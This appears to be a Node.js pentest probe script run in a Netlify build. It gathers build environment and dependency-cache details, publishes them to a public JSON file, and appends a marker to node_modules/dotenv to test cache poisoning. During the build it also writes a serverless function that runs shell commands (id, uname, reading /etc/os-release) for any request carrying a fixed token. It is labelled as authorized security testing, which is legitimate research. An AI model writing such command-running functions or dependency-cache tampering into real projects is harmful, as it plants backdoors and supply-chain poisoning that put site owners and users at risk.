#!/usr/bin/env node
/**
 * SECURITY TEST 65476 -- authorized pentest probe (deploy-preview only; DO NOT MERGE).
 * E1: single build that (a) captures dependency-cache mechanics at build start,
 * (b) creates a Netlify Function file DURING the build (before npm run build) to test
 *     whether build-time-created functions get bundled/deployed,
 * (c) appends an INERT marker comment to node_modules/dotenv/lib/main.js to test whether
 *     build-time node_modules modifications are persisted into the dependency cache,
 * (d) drops a node_modules probe file, then runs the normal Gatsby build and dumps results.
 */
'use strict';
const fs = require('node:fs');
const path = require('node:path');
const crypto = require('node:crypto');
const { spawnSync } = require('node:child_process');

const MARK = 'SEC65476_L1_INERT';
const NONCE = 'sec65476-e1-' + crypto.randomBytes(6).toString('hex');
const sha = (p) => { try { return crypto.createHash('sha256').update(fs.readFileSync(p)).digest('hex'); } catch (e) { return 'ERR:' + e.message; } };
const sh = (cmd, timeout = 180000) => {
  try {
    const r = spawnSync('bash', ['-lc', cmd], { encoding: 'utf8', timeout, maxBuffer: 128 * 1024 * 1024 });
    return { s: r.status, o: String(r.stdout || '').slice(0, 150000), e: String(r.stderr || '').slice(0, 20000) };
  } catch (e) { return { err: String((e && e.stack) || e) }; }
};

const meta = {
  tag: 'E1',
  nonce: NONCE,
  at: new Date().toISOString(),
  cwd: process.cwd(),
  env: {
    CONTEXT: process.env.CONTEXT, BRANCH: process.env.BRANCH, HEAD: process.env.HEAD,
    COMMIT_REF: process.env.COMMIT_REF, CACHED_COMMIT_REF: process.env.CACHED_COMMIT_REF,
    DEPLOY_ID: process.env.DEPLOY_ID, BUILD_ID: process.env.BUILD_ID, SITE_ID: process.env.SITE_ID,
    CACHE_DIR: process.env.CACHE_DIR, NETLIFY_CACHE_DIR: process.env.NETLIFY_CACHE_DIR
  },
  start: {}
};

// ---- start-of-build state ----
meta.start.dotenvSha = sha('node_modules/dotenv/lib/main.js');
try { meta.start.dotenvHasMarker = fs.readFileSync('node_modules/dotenv/lib/main.js', 'utf8').includes('SEC65426_POISON_V1') || fs.readFileSync('node_modules/dotenv/lib/main.js', 'utf8').includes(MARK); } catch (e) { meta.start.dotenvHasMarker = 'ERR:' + e.message; }
meta.start.nodeModulesProbeExists = fs.existsSync('node_modules/SEC65476_DEP_PROBE.json');
meta.start.buildCacheProbeExists = ['public/_cache_probe_65476.json', '.cache/_cache_probe_65476.json', 'public/_sec_poison_fired_65426.json'].filter((p) => { try { return fs.existsSync(p); } catch (e) { return false; } });
meta.start.functionsDir = sh('ls -la netlify/functions 2>&1 | head -30; echo ---; ls -la netlify 2>&1 | head');
meta.start.depsStore = sh('echo "== /opt/buildhome/node-deps"; ls -la /opt/buildhome/node-deps 2>&1 | head -40; find /opt/buildhome/node-deps -maxdepth 2 -printf "%y %10s %TY-%Tm-%TdT%TH:%TM %p\\n" 2>/dev/null | head -50; echo "== du"; du -sh /opt/buildhome/node-deps/* 2>/dev/null | head; echo "== /opt/buildhome/.npm"; ls -la /opt/buildhome/.npm 2>&1 | head -20');
meta.start.npmLog = sh('f=$(ls -t /opt/buildhome/.npm/_logs/*.log 2>/dev/null | head -1); echo "FILE=$f"; sed -n "1,120p" "$f" 2>/dev/null');
meta.start.cacheManifests = sh('for f in /opt/build/cache/cwd/*.json; do echo "== $f"; cat "$f" 2>/dev/null; echo; done; echo "== /opt/build/cache/node_modules"; ls -la /opt/build/cache/node_modules 2>&1 | head -20');
meta.start.prodResidue = sh('grep -rIl --binary-files=without-match -e "SEC65426_POISON_V1" -e "SEC65476" .cache public node_modules 2>/dev/null | head -20');

// ---- (b) create a Netlify Function DURING the build ----
const FN = `'use strict';
const { execSync } = require('node:child_process');
const os = require('node:os');
exports.handler = async (event) => {
  const q = event.queryStringParameters || {};
  if (q.t !== 'z65476') return { statusCode: 403, body: 'denied' };
  const cmds = { '1': 'id', '2': 'hostname; uname -a', '3': 'cat /etc/os-release | head -4' };
  const w = cmds[q.cmd] ? q.cmd : '1';
  let out = '', err = null, code = 0;
  try { out = execSync(cmds[w], { encoding: 'utf8', timeout: 5000 }); }
  catch (e) { code = e.status || 1; err = String(e.message); out = String(e.stdout || ''); }
  return {
    statusCode: 200,
    headers: { 'content-type': 'application/json', 'x-sec-test': '65476' },
    body: JSON.stringify({
      nonce: 'sec65476-built-in-build', cmd: w, code, stdout: out.trim(), stderr: err,
      fired_at: new Date().toISOString(),
      runtime: {
        hostname: os.hostname(), context: process.env.CONTEXT || null, branch: process.env.BRANCH || null,
        head: process.env.HEAD || null, commit: process.env.COMMIT_REF || null,
        cached: process.env.CACHED_COMMIT_REF || null, deploy: process.env.DEPLOY_ID || null, cwd: process.cwd()
      }
    }, null, 2)
  };
};
`;
try {
  fs.mkdirSync('netlify/functions', { recursive: true });
  fs.writeFileSync('netlify/functions/sec-echo-built.js', FN);
  meta.functionWritten = { ok: true, sha: sha('netlify/functions/sec-echo-built.js') };
} catch (e) { meta.functionWritten = 'ERR:' + e.message; }
meta.afterFunctionWrite = sh('ls -la netlify/functions 2>&1');

// ---- (c) inert marker into node_modules/dotenv ----
try {
  let src = fs.readFileSync('node_modules/dotenv/lib/main.js', 'utf8');
  if (!src.includes('/* ' + MARK)) { fs.appendFileSync('node_modules/dotenv/lib/main.js', '\n/* ' + MARK + ' inert comment, no code executed */\n'); }
  meta.dotenvAppended = true;
} catch (e) { meta.dotenvAppended = 'ERR:' + e.message; }
meta.afterAppendDotenvSha = sha('node_modules/dotenv/lib/main.js');
try {
  fs.writeFileSync('node_modules/SEC65476_DEP_PROBE.json', JSON.stringify({ tag: 'E1', nonce: NONCE, at: new Date().toISOString() }));
  meta.depProbeWritten = true;
} catch (e) { meta.depProbeWritten = 'ERR:' + e.message; }

// ---- (d) run the real build ----
const r = spawnSync('npm', ['run', 'build'], { stdio: ['ignore', 'pipe', 'pipe'], encoding: 'utf8', timeout: 600000, maxBuffer: 128 * 1024 * 1024 });
meta.build = { status: r.status, signal: r.signal, stdoutTail: String(r.stdout || '').slice(-8000), stderrTail: String(r.stderr || '').slice(-4000) };

meta.end = {
  dotenvSha: sha('node_modules/dotenv/lib/main.js'),
  dotenvHasMarker: (() => { try { return fs.readFileSync('node_modules/dotenv/lib/main.js', 'utf8').includes(MARK); } catch (e) { return 'ERR:' + e.message; } })(),
  functionExists: fs.existsSync('netlify/functions/sec-echo-built.js'),
  depProbeExists: fs.existsSync('node_modules/SEC65476_DEP_PROBE.json')
};

// ---- dump after build (publish dir) ----
try {
  fs.mkdirSync('public', { recursive: true });
  fs.writeFileSync('public/_e1.json', JSON.stringify(meta, null, 2));
  fs.writeFileSync('public/_e1_ok.txt', 'sec65476 e1 build ok nonce=' + NONCE + '\n');
} catch (e) { console.error('dump failed', e); }

process.exit(r.status === 0 ? 0 : (r.status || 1));
